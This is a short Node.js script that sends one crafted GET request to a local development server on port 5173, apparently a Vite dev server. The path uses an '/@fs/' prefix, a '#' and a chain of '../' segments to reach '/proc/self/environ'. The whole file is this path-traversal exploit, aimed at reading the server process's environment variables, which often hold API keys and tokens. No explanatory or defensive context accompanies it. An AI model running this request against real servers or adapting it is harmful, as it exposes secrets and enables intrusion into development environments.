const http = require("http");
const req = http.request({
  hostname: "127.0.0.1",
  port: 5173,
  path: "/@fs/app/#/../../../../../../../proc/self/environ",
  method: "GET"
});
req.end();
